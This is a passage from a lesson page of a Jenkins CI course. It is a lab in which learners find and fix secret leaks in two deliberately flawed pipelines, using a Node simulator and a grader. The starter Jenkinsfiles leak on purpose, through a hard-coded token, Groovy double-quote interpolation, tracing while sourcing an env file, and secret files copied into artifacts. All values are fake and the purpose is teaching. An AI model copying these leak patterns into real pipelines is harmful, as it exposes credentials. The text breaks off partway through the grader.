<p>You need: the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a>, Node 22.18 or newer, curl, shellcheck (a shell script linter). The local part needs <strong>no</strong> Docker or Jenkins. The real-Jenkins part needs the Jenkins and agent built in lesson 0.1. Windows: work inside WSL (Linux running inside Windows).</p>
<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-6-1-che-bi-mat">GitHub Actions 6.1 — masking</a>, <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy VPS 4.5 — rotating a secret</a> and <a href="/courses/log-tu-a-den-z/learn?lessonSlug=log-16-3-khong-log-bi-mat">Logging 16.3 — never log secrets</a>: masking is only string replacement, a leaked secret must be changed where it was issued, and a log is no place for secrets. This lab does not teach those again. It makes you apply them to what is specific to Jenkins: IDs, kinds, folders, <code>withCredentials</code>, Groovy quotes, <code>sh -xe</code>, artifacts, the workspace.</p></div>

<h3>The situation: "but deployment works fine"</h3>
<p>A made-up scenario. In your first internship week your mentor writes: "The client has a security audit coming. Check our two LabFlow pipelines for leaking secrets." You open Jenkins: both jobs have been green for weeks. The author left one line: "All passwords are in credentials, the log is fine."</p>
<p>That is half true. Think of the credential store as a properly locked key cabinet. But whoever borrows a key photographs it into the group chat, cuts a spare for their desk drawer, and reads the tooth pattern over the radio. The cabinet is still locked; the key is out. To find out, do not look at the cabinet. <strong>Follow the key</strong>.</p>
<p>How you follow it here: put <strong>fake, random</strong> secrets in the store, run the pipelines, then search for exactly those strings in everything the build left behind. Such a planted string is often called a <em>canary</em> (like the miner's canary: something placed on purpose to signal a leak).</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">Set up the handover</span><span class="lz-d">Two Jenkinsfiles, a fake store, an inventory, a revocation plan.</span></div><div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">Draw the leak map</span><span class="lz-d">Run both jobs with fake secrets and see where the strings show up.</span></div><div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">Fix and grade</span><span class="lz-d">Ten criteria, one point each, graded by a program.</span></div><div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">Take it to real Jenkins</span><span class="lz-d">Folders, fake credentials, search the real logs.</span></div></div>

<h3>Chapter 4 map: four questions for every secret</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">4.1</span><div class="lz-nbody"><div class="lz-ntitle">Which secrets does this pipeline use, and is any of them in Git?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-1-neu-da-hoc">The credential store</a>: the Jenkinsfile only names IDs; inventory names and owners.</div></div></div><div class="lz-node"><span class="lz-badge">4.2</span><div class="lz-nbody"><div class="lz-ntitle">Which kind, stored at which level, opened in which block?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-2-credentials">Kinds, scopes, folders, <code>withCredentials</code></a>.</div></div></div><div class="lz-node"><span class="lz-badge">4.3</span><div class="lz-nbody"><div class="lz-ntitle">By which road does the value leave that block?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-3-ro-ri">Double quotes, <code>set -x</code>, arguments, files, permissions; revocation order</a>.</div></div></div><div class="lz-node"><span class="lz-badge">4.4</span><div class="lz-nbody"><div class="lz-ntitle">Does it need to be stored in Jenkins at all?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-4-4-ben-ngoai">Vault, OIDC, short-lived secrets</a>: used in the extra challenge and the milestone.</div></div></div></div>
<p>Five places a secret tends to fall into, in the order a build passes them. The lab searches exactly these five:</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">1. Groovy string</span><span class="lz-v">The script text the controller (the coordinating server) hands to the agent (the machine running the build). Double quotes paste values in here.</span></div><div class="lz-layer"><span class="lz-k">2. Build log</span><span class="lz-v">The <code>sh -xe</code> trace (the shell echoing each command) and everything commands print, after <code>****</code> masking.</span></div><div class="lz-layer"><span class="lz-k">3. Command arguments</span><span class="lz-v">Whatever sits on an external program's command line; <code>ps</code> (process list) can read it.</span></div><div class="lz-layer"><span class="lz-k">4. Artifacts</span><span class="lz-v">Files the build keeps for download; they outlive the build.</span></div><div class="lz-layer"><span class="lz-k">5. Workspace</span><span class="lz-v">The working directory on the agent, still there for the next build and for anyone who gets onto the machine.</span></div></div>

<h3>The task and requirements</h3>
<p>Fix five files in <code>ban-giao/</code> (the handover folder): <code>Jenkinsfile</code> (job <code>ci</code>), <code>Jenkinsfile.deploy</code> (job <code>deploy</code>), <code>kho.yaml</code> (store), <code>kiem-ke.yaml</code> (inventory), <code>thu-hoi.yaml</code> (revocation). Do <strong>not</strong> edit the <code>.mjs</code> files to get through.</p>
<ol>
<li>The pipelines still do their work: job <code>ci</code> reaches the image registry; job <code>deploy</code> checks the database and calls the deploy endpoint.</li>
<li>No secret is hard-coded in a Jenkinsfile.</li>
<li>The Groovy string handed to the agent contains no secret value.</li>
<li>The build log contains no secret, including Base64 (a text encoding anyone can decode) or reversed.</li>
<li>The arguments of <code>curl</code> contain no secret.</li>
<li>Archived artifacts contain no secret.</li>
<li>After the build, no file left in the workspace contains a secret.</li>
<li>Job <code>ci</code> (which also runs unreviewed code) cannot reach any production credential (production: the live system serving users).</li>
<li><code>thu-hoi.yaml</code>: a revocation plan for the leaked deploy token, in the right order, without turning the pipeline red midway.</li>
<li><code>kiem-ke.yaml</code>: every ID the two Jenkinsfiles call has an owner, an expiry date in the future and a way to revoke it.</li>
</ol>

<h3>Starter code: build the handover folder</h3>
<p>Create <code>jgc-lab/b45</code> and run <code>npm install js-yaml@4</code> inside it (a YAML reader library). Every file below lives in <code>b45</code>. Create <code>b45/ban-dau</code> (the original) and save the five inherited files there. Every value in this lab is fake. First, <code>ban-dau/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    REGISTRY_URL = 'http://127.0.0.1:20420'
  }
  stages {
    stage('Test') {
      steps {
        sh 'echo "test LabFlow (rut gon cho lab)"'
      }
    }
    stage('Kiem registry') {
      steps {
        withCredentials([usernamePassword(credentialsId: 'labflow-registry',
                         usernameVariable: 'REG_USR', passwordVariable: 'REG_PSW')]) {
          sh "curl -sS -f -u &#36;{REG_USR}:&#36;{REG_PSW} &#36;{REGISTRY_URL}/v2/"
        }
      }
    }
  }
}</code></pre>
<p>Second, <code>ban-dau/Jenkinsfile.deploy</code>. <code>APP_URL</code> points at a fake server the simulator starts on <code>127.0.0.1:20420</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  environment {
    APP_URL = 'http://127.0.0.1:20420'
    DEPLOY_TOKEN = 'gia-token-ghi-cung-7f3a91c2'
  }
  stages {
    stage('Cau hinh') {
      steps {
        withCredentials([file(credentialsId: 'labflow-env', variable: 'ENV_FILE')]) {
          sh '''
            . "$ENV_FILE"
            mkdir -p dist
            cp "$ENV_FILE" dist/cau-hinh.env
            curl -sS -f -H "X-Db-Password: $DB_PASSWORD" "$APP_URL/db-check"
          '''
        }
      }
    }
    stage('Deploy') {
      steps {
        sh "curl -sS -f -X POST -H 'Authorization: Bearer &#36;{DEPLOY_TOKEN}' &#36;{APP_URL}/deploy"
        sh 'echo "da deploy" &gt; dist/bao-cao.txt'
        archiveArtifacts artifacts: 'dist/**'
      }
    }
  }
}</code></pre>
<p>Third, <code>ban-dau/kho.yaml</code>. A <strong>simulated</strong> credential store in a format invented for this lab: which job sits in which folder, where each credential lives, with which scope (<code>moi_truong</code> means environment):</p>
<pre><code class="language-yaml"># The lab's SIMULATED credential store. A format invented for this lesson, NOT JCasC.
jobs:
  ci:     { file: Jenkinsfile,        folder: /labflow/ci }
  deploy: { file: Jenkinsfile.deploy, folder: /labflow/prod }
credentials:
  - { id: labflow-registry,     loai: username-password, folder: /, scope: global, moi_truong: lab }
  - { id: labflow-env,          loai: file,              folder: /, scope: global, moi_truong: production }
  - { id: labflow-deploy-token, loai: text,              folder: /, scope: global, moi_truong: production }
  - { id: jenkins-agent-ssh,    loai: ssh,               folder: /, scope: system, moi_truong: ha-tang }</code></pre>
<p>Fourth and fifth, <code>ban-dau/kiem-ke.yaml</code> and <code>ban-dau/thu-hoi.yaml</code>:</p>
<pre><code class="language-yaml"># Inventory: names and management data ONLY, NEVER values
credentials:
  - id: labflow-registry
    nguoi_giu: khong-ro</code></pre>
<pre><code class="language-yaml"># The hard-coded deploy token is in Git and in logs. The previous owner planned to:
buoc:
  - xoa_log
  - go_khoi_git
  - cap_moi
  - cap_nhat_kho</code></pre>
<p>Save <code>00-dung.sh</code> next to <code>ban-dau</code>. It copies the original to <code>ban-giao/</code>, the copy you may edit. <strong>Running it again deletes your work in progress.</strong></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Recreates ban-giao/ from the original ban-dau/. RUNNING IT AGAIN DELETES your edits.
set -euo pipefail
cd "$(dirname "$0")"
rm -rf ban-giao
cp -R ban-dau ban-giao
ls ban-giao</code></pre>
<p>Run <code>chmod +x 00-dung.sh &amp;&amp; ./00-dung.sh</code>. Output on the authoring machine:</p>
<div class="out">Jenkinsfile
Jenkinsfile.deploy
kho.yaml
kiem-ke.yaml
thu-hoi.yaml</div>
<p>Next, two "machinery" files. <code>doc-jf.mjs</code> is the Jenkinsfile reader from lesson 2.1; it only understands structure by braces:</p>
<pre><code class="language-javascript">// Reads a Jenkinsfile into a tree by { }. Does NOT understand Groovy: enough for a declarative skeleton.
const MANH = /'''[&#92;s&#92;S]*?'''|'(?:&#92;&#92;.|[^'&#92;&#92;&#92;n])*'|"(?:&#92;&#92;.|[^"&#92;&#92;&#92;n])*"|&#92;/&#92;/[^&#92;n]*|&#92;/&#92;*[&#92;s&#92;S]*?&#92;*&#92;/|[&#92;s&#92;S]/g;

export function docCay(chu) {
  const goc = { head: '', dong: 0, con: [], chamPhay: [] };
  const chong = [goc];
  let dem = '', dongDau = 1, dong = 1, ngoac = 0;
  const chot = () =&gt; {
    if (dem.trim()) chong.at(-1).con.push({ head: dem.trim(), dong: dongDau, con: null });
    dem = '';
  };
  for (const [m] of chu.matchAll(MANH)) {
    if (m.startsWith('//') || m.startsWith('/*')) { /* skip comments */ }
    else if (m === '{') {
      const nut = { head: dem.trim(), dong: dem.trim() ? dongDau : dong, con: [] };
      chong.at(-1).con.push(nut);
      chong.push(nut);
      dem = '';
    } else if (m === '}') { chot(); chong.pop(); }
    else if (m === '&#92;n' &amp;&amp; ngoac === 0) chot();
    else {
      if (m === ';' &amp;&amp; ngoac === 0) goc.chamPhay.push(dong);
      if (m === '(') ngoac++;
      if (m === ')') ngoac--;
      if (!dem.trim()) dongDau = dong;
      dem += m;
    }
    dong += m.split('&#92;n').length - 1;
  }
  chot();
  if (chong.length !== 1) throw new Error('thiếu hoặc thừa dấu { }');
  return goc;
}

export const ten = (nut) =&gt; nut.head.split(/[&#92;s(]/)[0];
export const tim = (nut, t) =&gt; nut?.con?.find((c) =&gt; ten(c) === t);
export const tenStage = (nut) =&gt; nut.head.match(/&#92;(&#92;s*['"](.*)['"]&#92;s*&#92;)/)?.[1];</code></pre>
<p><code>jenkins-gia.mjs</code> plays Jenkins. Skimming its comments is enough; what matters is that it <strong>really</strong> runs each <code>sh</code> step with your machine's shell, and puts a <code>curl</code> "with a camera" in front that records its arguments before calling the real <code>curl</code>. Its messages are in Vietnamese because the lab files are shared by both languages:</p>
<pre><code class="language-javascript">// SIMULATED build: reads your Jenkinsfile + kho.yaml, REALLY runs the sh steps with sh -xe
// (the flags the sh step uses when the script has no #! line), calls a fake server on 127.0.0.1, records
// everything the build leaves behind. Understands only the Groovy listed below; stops on anything else.
import fs from 'node:fs';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import yaml from 'js-yaml';
import { docCay, ten, tim, tenStage } from './doc-jf.mjs';

const CONG = 20420;
const curlThat = execFileSync('sh', ['-c', 'command -v curl'], { encoding: 'utf8' }).trim();
const gia = () =&gt; 'gia-' + crypto.randomBytes(9).toString('hex'); // FAKE secrets, new on every run

export function docThuMuc(dir) {
  const doc = (f) =&gt; fs.readFileSync(path.join(dir, f), 'utf8');
  return { dir, doc, kho: yaml.load(doc('kho.yaml')) };
}

// a job in folder F sees global credentials stored at F or at a parent folder of F
export const thayDuoc = (kho, folder) =&gt; kho.credentials.filter((c) =&gt;
  c.scope === 'global' &amp;&amp; (c.folder === '/' || folder === c.folder || folder.startsWith(c.folder + '/')));

const THOAT = { n: '&#92;n', t: '&#92;t' };
// Groovy strings: double quotes interpolate $x and &#36;{x}; single quotes do not; &#92; escapes in both
function chuoi(tho, bien) {
  const q = ["'''", '"""', "'", '"'].find((x) =&gt; tho.startsWith(x));
  if (!q || !tho.endsWith(q)) throw new Error(&#96;mô phỏng không đọc được chuỗi: &#36;{tho}&#96;);
  const than = tho.slice(q.length, -q.length);
  return than.replace(/&#92;&#92;([&#92;s&#92;S])|&#92;$&#92;{(?:env&#92;.)?(&#92;w+)&#92;}|&#92;$(?:env&#92;.)?([A-Za-z_]&#92;w*)/g, (m, thoat, a, b) =&gt; {
    if (thoat !== undefined) return THOAT[thoat] ?? thoat;
    if (q[0] !== '"') return m;
    const t = a ?? b;
    if (!(t in bien)) throw new Error(&#96;Groovy không biết biến &#36;{t}&#96;);
    return bien[t];
  });
}

export async function chayJob({ dir, doc, kho }, tenJob, bimat) {
  const job = kho.jobs[tenJob];
  const pl = tim(docCay(doc(job.file)), 'pipeline');
  const tam = fs.mkdtempSync(fileURLToPath(new URL('tam-build-', import.meta.url)));
  const [ws, wsTam, bin, artifacts] = ['ws', 'ws@tmp', 'bin', 'artifacts'].map((d) =&gt; path.join(tam, d));
  for (const d of [ws, wsTam, bin, artifacts]) fs.mkdirSync(d);
  const doiSoLog = path.join(tam, 'doi-so.log');
  fs.writeFileSync(doiSoLog, '');
  // curl "with a camera": record the arguments, then call the real curl
  fs.writeFileSync(path.join(bin, 'curl'), &#96;#!/bin/sh&#92;nprintf '%s&#92;&#92;n' "$@" &gt;&gt; "&#36;{doiSoLog}"&#92;nexec &#36;{curlThat} "$@"&#92;n&#96;, { mode: 0o755 });

  const kq = { log: '', groovy: '', hong: null, goiDung: new Set(), artifacts: '', conLai: '', doiSo: '' };
  const may = http.createServer((req, res) =&gt; {
    const h = req.headers;
    const dung = {
      '/v2/': h.authorization === 'Basic ' + Buffer.from(&#96;robot-ci:&#36;{bimat.registry}&#96;).toString('base64'),
      '/db-check': h['x-db-password'] === bimat.db,
      '/deploy': req.method === 'POST' &amp;&amp; bimat.tokenConSong.some((t) =&gt; h.authorization === &#96;Bearer &#36;{t}&#96;),
    }[req.url];
    if (dung) kq.goiDung.add(req.url);
    res.writeHead(dung ? 200 : 401).end();
  });
  const che = new Set(); // values of secret VARIABLES; file contents are not in here
  const ghiLog = (chu) =&gt; { for (const g of che) chu = chu.replaceAll(g, '****'); kq.log += chu; };

  function gan(id, kieu) {
    const c = thayDuoc(kho, job.folder).find((x) =&gt; x.id === id);
    if (!c) throw new Error(&#96;CredentialNotFound: job ở &#36;{job.folder} không thấy "&#36;{id}"&#96;);
    if (c.loai !== kieu) throw new Error(&#96;credential "&#36;{id}" là loại &#36;{c.loai}, binding đòi &#36;{kieu}&#96;);
    if (kieu === 'text') return bimat.token;
    if (kieu === 'username-password') return ['robot-ci', bimat.registry];
    const tep = path.join(wsTam, &#96;secret-&#36;{id}&#96;);
    fs.writeFileSync(tep, &#96;DB_USER=labflow&#92;nDB_PASSWORD=&#36;{bimat.db}&#92;n&#96;, { mode: 0o600 });
    return tep;
  }

  function moiTruong(khoi, cu) {
    const m = { ...cu };
    for (const d of khoi?.con ?? []) {
      const [, t, ve] = d.head.match(/^(&#92;w+)&#92;s*=&#92;s*([&#92;s&#92;S]+)$/) ?? [];
      if (!t) throw new Error(&#96;mô phỏng không hiểu dòng environment: &#36;{d.head}&#96;);
      const id = ve.match(/^credentials&#92;(&#92;s*'([^']+)'&#92;s*&#92;)$/)?.[1];
      if (!id) { m[t] = chuoi(ve, m); continue; }
      const loai = kho.credentials.find((x) =&gt; x.id === id)?.loai ?? 'text';
      const v = gan(id, loai);
      if (Array.isArray(v)) { m[&#96;&#36;{t}_USR&#96;] = v[0]; m[&#96;&#36;{t}_PSW&#96;] = v[1]; m[t] = v.join(':'); che.add(m[t]).add(v[1]); }
      else { m[t] = v; che.add(v); }
    }
    return m;
  }

  const sh = (script, bien) =&gt; new Promise((ok) =&gt; {
    const tep = path.join(wsTam, 'script.sh');
    fs.writeFileSync(tep, script);
    const p = spawn('sh', ['-xe', tep], { cwd: ws, env: { ...bien, PATH: &#96;&#36;{bin}:&#36;{process.env.PATH}&#96;, HOME: tam }, timeout: 8000 });
    let ra = '';
    p.stdout.on('data', (d) =&gt; { ra += d; });
    p.stderr.on('data', (d) =&gt; { ra += d; });
    p.on('close', (ma) =&gt; { ghiLog(ra); ok(ma); });
  });

  async function buoc(n, bien) {
    const t = ten(n);
    if (t === 'withCredentials') {
      const m = { ...bien };
      const cheCu = [...che];
      for (const [, kieu, ts] of n.head.matchAll(/&#92;b(string|file|usernamePassword)&#92;(([^)]*)&#92;)/g)) {
        const lay = (k) =&gt; ts.match(new RegExp(&#96;&#36;{k}:&#92;&#92;s*'([^']+)'&#96;))?.[1];
        const v = gan(lay('credentialsId'), { string: 'text', file: 'file', usernamePassword: 'username-password' }[kieu]);
        if (kieu === 'usernamePassword') { m[lay('usernameVariable')] = v[0]; m[lay('passwordVariable')] = v[1]; che.add(v[1]); }
        else { m[lay('variable')] = v; che.add(v); }
      }
      for (const c of n.con) await buoc(c, m);
      for (const f of fs.readdirSync(wsTam)) if (f.startsWith('secret-')) fs.rmSync(path.join(wsTam, f));
      che.clear();
      cheCu.forEach((g) =&gt; che.add(g));
    } else if (t === 'sh' || t === 'echo') {
      const script = chuoi(n.head.slice(t.length).trim(), bien);
      kq.groovy += script + '&#92;n';
      if (t === 'echo') ghiLog(script + '&#92;n');
      else if (await sh(script, bien)) throw new Error('một bước sh trả mã lỗi khác 0');
    } else if (t === 'archiveArtifacts') {
      const mau = n.head.match(/'([^']+)'/)[1];
      const [thuMuc, duoi] = [path.dirname(mau), path.basename(mau)];
      const goc = path.join(ws, thuMuc);
      const ds = !fs.existsSync(goc) ? [] : /^&#92;*+$/.test(duoi) ? fs.readdirSync(goc) : fs.readdirSync(goc).filter((f) =&gt; f === duoi);
      if (!ds.length) throw new Error(&#96;archiveArtifacts: không có tệp nào khớp &#36;{mau}&#96;);
      for (const f of ds) fs.copyFileSync(path.join(goc, f), path.join(artifacts, f));
    } else if (t === 'deleteDir' || t === 'cleanWs') {
      for (const f of fs.readdirSync(ws)) fs.rmSync(path.join(ws, f), { recursive: true, force: true });
    } else throw new Error(&#96;mô phỏng không hiểu bước: &#36;{n.head}&#96;);
  }

  const gom = (d) =&gt; fs.readdirSync(d, { recursive: true, withFileTypes: true })
    .filter((e) =&gt; e.isFile()).map((e) =&gt; fs.readFileSync(path.join(e.parentPath, e.name), 'utf8')).join('&#92;n');

  try {
    await new Promise((ok, no) =&gt; may.once('error', no).listen(CONG, '127.0.0.1', ok));
    let bien = {};
    try {
      bien = moiTruong(tim(pl, 'environment'), {});
      for (const s of tim(pl, 'stages').con) {
        ghiLog(&#96;--- stage &#36;{tenStage(s)}&#92;n&#96;);
        const b = moiTruong(tim(s, 'environment'), bien);
        for (const n of tim(s, 'steps').con) await buoc(n, b);
      }
    } catch (e) {
      kq.hong = e.message;
    }
    // post: only always and cleanup are understood; they run on green and red builds
    for (const dk of ['always', 'cleanup']) for (const n of tim(tim(pl, 'post'), dk)?.con ?? []) await buoc(n, bien);
    kq.artifacts = gom(artifacts);
    kq.conLai = gom(ws);
    kq.doiSo = fs.readFileSync(doiSoLog, 'utf8');
  } finally {
    may.closeAllConnections();
    may.close();
    fs.rmSync(tam, { recursive: true, force: true });
  }
  return kq;
}

export async function chayHai(ct) {
  const bimat = { registry: gia(), db: gia(), token: gia() };
  // a hard-coded token (if still there) keeps working: nobody revoked it
  const quet = (f) =&gt; [...ct.doc(f).matchAll(/(?:TOKEN|PASSWORD|SECRET)&#92;w*&#92;s*=&#92;s*'([^']+)'/g)].map((m) =&gt; m[1]);
  const cungDeploy = quet('Jenkinsfile.deploy');
  bimat.tokenConSong = [bimat.token, ...cungDeploy];
  // criterion 2 counts both files, not only the deploy job
  const ghiCung = [...quet('Jenkinsfile'), ...cungDeploy];
  const ten3 = { 'mật khẩu registry': [bimat.registry], 'mật khẩu CSDL': [bimat.db], 'token deploy': bimat.tokenConSong };
  const kq = {};
  for (const j of ['ci', 'deploy']) kq[j] = await chayJob(ct, j, bimat);
  // forms of a secret: plain, Base64, reversed
  const dang = (v) =&gt; [v, Buffer.from(v).toString('base64'), Buffer.from(&#96;robot-ci:&#36;{v}&#96;).toString('base64'), [...v].reverse().join('')];
  const coTrong = (chu) =&gt; Object.entries(ten3).filter(([, ds]) =&gt; ds.some((v) =&gt; dang(v).some((d) =&gt; chu.includes(d)))).map(([t]) =&gt; t);
  return { kq, coTrong, ghiCung };
}</code></pre>

<h3>See it: the leak map</h3>
<p>Before changing anything, see where the secrets go. The table says what the simulation keeps and what it ignores. Read it first so you do not mistake this for Jenkins:</p>
<table><thead><tr><th>Rules kept</th><th>Ignored</th></tr></thead><tbody>
<tr><td>Double-quoted strings are interpolated by Groovy first (values pasted in); single-quoted ones are not</td><td>All other Groovy syntax, <code>script</code> blocks, <code>when</code>, stage-level <code>post</code> (only pipeline-level <code>post</code> is understood), Jenkins' interpolation warning</td></tr>
<tr><td><code>sh</code> steps run with <code>sh -xe</code>: real shell, real files, real HTTP on 127.0.0.1</td><td>Separate agents; both jobs run one after the other on your machine</td></tr>
<tr><td>Only the value of secret variables is masked (password, token, file path); file contents are not</td><td>The extra masked forms of the real Credentials Binding plugin</td></tr>
<tr><td>A job sees <code>global</code> credentials in its folder and parent folders; no job sees <code>system</code> ones</td><td>Domains, user permissions, duplicate IDs across folders</td></tr>
</tbody></table>
<p>Save <code>01-ro-o-dau.mjs</code> ("where does it leak"):</p>
<pre><code class="language-javascript">// "Leak map": run both jobs, then search for each fake secret in five places. Use: node 01-ro-o-dau.mjs ban-giao
import { docThuMuc, chayHai, thayDuoc } from './jenkins-gia.mjs';

const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
const { kq, coTrong, ghiCung } = await chayHai(ct);
const NOI = [['groovy', 'chuỗi Groovy giao cho agent'], ['log', 'log build (đã che)'],
  ['doiSo', 'đối số của curl'], ['artifacts', 'artifact đã lưu'], ['conLai', 'workspace sau build']];

console.log('MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/');
for (const [j, k] of Object.entries(kq)) {
  const job = ct.kho.jobs[j];
  console.log(&#96;&#92;n== job &#36;{j} (&#36;{job.file}, folder &#36;{job.folder}): &#36;{k.hong ? &#96;ĐỎ — &#36;{k.hong}&#96; : 'XANH'}&#96;);
  console.log(&#96;   dịch vụ giả nhận đúng bí mật: &#36;{[...k.goiDung].join(' ') || 'không lần nào'}&#96;);
  for (const [khoa, nhan] of NOI) console.log(&#96;   &#36;{nhan.padEnd(28)} &#36;{coTrong(k[khoa]).join(', ') || '—'}&#96;);
  console.log(&#96;   với tới được: &#36;{thayDuoc(ct.kho, job.folder).map((c) =&gt; &#96;&#36;{c.id}[&#36;{c.moi_truong}]&#96;).join(' ')}&#96;);
}
console.log(&#96;&#92;n== bí mật ghi cứng trong hai Jenkinsfile: &#36;{ghiCung.length}&#96;);</code></pre>
<p>Run <code>node 01-ro-o-dau.mjs ban-giao</code>. Fake secrets are generated anew each time, and the program prints only the <em>name</em> of a secret, never its value. In the output, "mật khẩu registry" is the registry password, "mật khẩu CSDL" the database password, "token deploy" the deploy token, "XANH/ĐỎ" green/red, and the last line "bí mật ghi cứng trong hai Jenkinsfile" counts hard-coded secrets in the two Jenkinsfiles:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — quy tắc theo jenkins.io/doc/book/pipeline/jenkinsfile/

== job ci (Jenkinsfile, folder /labflow/ci): XANH
   dịch vụ giả nhận đúng bí mật: /v2/
   chuỗi Groovy giao cho agent  mật khẩu registry
   log build (đã che)           —
   đối số của curl              mật khẩu registry
   artifact đã lưu              —
   workspace sau build          —
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== job deploy (Jenkinsfile.deploy, folder /labflow/prod): XANH
   dịch vụ giả nhận đúng bí mật: /db-check /deploy
   chuỗi Groovy giao cho agent  token deploy
   log build (đã che)           mật khẩu CSDL, token deploy
   đối số của curl              mật khẩu CSDL, token deploy
   artifact đã lưu              mật khẩu CSDL
   workspace sau build          mật khẩu CSDL
   với tới được: labflow-registry[lab] labflow-env[production] labflow-deploy-token[production]

== bí mật ghi cứng trong hai Jenkinsfile: 1</div>
<p>Read the five location rows top to bottom: Groovy string, masked build log, <code>curl</code> arguments, archived artifacts, leftover workspace. Then, slowly:</p>
<ul>
<li><strong>Both jobs are GREEN.</strong> Green only says "every command returned 0". It says nothing about secrets.</li>
<li><strong>Job ci: clean log, still leaking.</strong> In the simulation a reader sees <code>-u robot-ci:****</code> and relaxes. But the double quotes pasted the password into the script, and <code>curl</code> received it on its command line.</li>
<li><strong>Job deploy leaks in all five places.</strong> The hard-coded token is not masked because Jenkins does not know it is a secret. The database password lives in a file, and <code>. "$ENV_FILE"</code> while tracing prints every assignment.</li>
<li><strong>The last row ("can reach").</strong> Job <code>ci</code> uses no production credential, yet it <em>can call</em> both. Whoever can edit its pipeline can use them.</li>
</ul>
<div class="pitfall co-tieu-de"><p><strong>Trap — you see <code>****</code> in the log and conclude "the pipeline is safe".</strong> The stars only say one string was replaced in one place: the log. In the handover, job <code>ci</code> has a clean log while the password still sits in the string sent to the agent and on the command line. Avoid it: check all five places, and plant a fake string to <em>search for</em> instead of trusting your eyes.</p></div>

<h3>Rubric: a 10-point grader</h3>
<p>The rubric (scoring criteria) here is a program, so you cannot grade yourself kindly.</p>
<table><thead><tr><th>#</th><th>Criterion</th><th>Points</th><th>How the grader checks</th><th>Review</th></tr></thead><tbody>
<tr><td>1</td><td>Pipelines still do their work</td><td>1</td><td>The fake server receives the right secret on all three paths</td><td>4.2</td></tr>
<tr><td>2</td><td>Nothing hard-coded</td><td>1</td><td>Scans both Jenkinsfiles; catches only a <em>single-quoted</em> string assigned to a variable whose name contains TOKEN, PASSWORD or SECRET (uppercase)</td><td>4.1</td></tr>
<tr><td>3</td><td>Groovy pastes no secret</td><td>1</td><td>Searches the interpolated strings</td><td>4.3</td></tr>
<tr><td>4</td><td>Clean log</td><td>1</td><td>Searches the masked log: plain, Base64, reversed</td><td>4.3</td></tr>
<tr><td>5</td><td>Clean arguments</td><td>1</td><td>Reads what the camera <code>curl</code> recorded</td><td>4.3</td></tr>
<tr><td>6</td><td>Clean artifacts</td><td>1</td><td>Reads every archived file</td><td>4.3</td></tr>
<tr><td>7</td><td>Clean workspace</td><td>1</td><td>Reads every file left after the <code>post</code> block</td><td>4.2</td></tr>
<tr><td>8</td><td>Job ci cannot reach production</td><td>1</td><td>Resolves folder and scope in <code>kho.yaml</code></td><td>4.2</td></tr>
<tr><td>9</td><td>Revocation plan</td><td>1</td><td>Executes each step against a fake token issuer</td><td>4.3</td></tr>
<tr><td>10</td><td>Complete inventory</td><td>1</td><td>Compares Jenkinsfile IDs with <code>kiem-ke.yaml</code></td><td>4.1, 4.4</td></tr>
</tbody></table>
<p>Limits of criteria 2 and 8: <code>API_KEY = '…'</code>, a double-quoted string, or a token typed straight into a command line all get past criterion 2, so earning the point does not mean nothing is hard-coded. Criterion 8 only looks at what job <code>ci</code> can <em>call by ID</em>; it does not look at whether the two jobs share a machine (see "The attacker's view").</p>
<p>Criteria 3 to 8 count only when criterion 1 passes; otherwise deleting every step would also "leak nothing". Save <code>02-cham.mjs</code> (the grader):</p>
<pre><code class="language-javascript">// Grades lab 4 out of 10. Use: node 02-cham.mjs ban-giao
import yaml from 'js-yaml';
import { docThuMuc, chayHai, thayDuoc } from './jenkins-gia.mjs';
import { thuHoi } from './03-thu-hoi.mjs';

const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
const { kq, coTrong, ghiCung } = await chayHai(ct);
const hai = Object.values(kq);
const lamDu = !hai.some((k) =&gt; k.hong) &amp;&amp; kq.ci.goiDung.has('/v2/')
  &amp;&amp; kq.deploy.goiDung.has('/db-check') &amp;&amp; kq.deploy.goiDung.has('/deploy');
// if the pipeline no longer does its work, "no leak" means nothing
const sach = (khoa) =&gt; lamDu &amp;&amp; hai.every((k) =&gt; coTrong(k[khoa]).length === 0);
const jf = [ct.doc('Jenkinsfile'), ct.doc('Jenkinsfile.deploy')].join('&#92;n');
const dung = [...new Set([...jf.matchAll(/credentials(?:Id:&#92;s*|&#92;(&#92;s*)'([^']+)'/g)].map((m) =&gt; m[1]))];
const kiemKe = yaml.load(ct.doc('kiem-ke.yaml')).credentials ?? [];
const homNay = new Date();

const TIEU_CHI = [
  ['pipeline vẫn làm đủ: registry, kiểm CSDL, deploy', lamDu],
  ['không bí mật nào ghi cứng trong Jenkinsfile', ghiCung.length === 0],
  ['chuỗi Groovy giao cho agent không chứa bí mật', sach('groovy')],
  ['log build không chứa bí mật (kể cả Base64, viết ngược)', sach('log')],
  ['đối số của curl không chứa bí mật', sach('doiSo')],
  ['artifact đã lưu không chứa bí mật', sach('artifacts')],
  ['workspace sau build không còn bí mật', sach('conLai')],
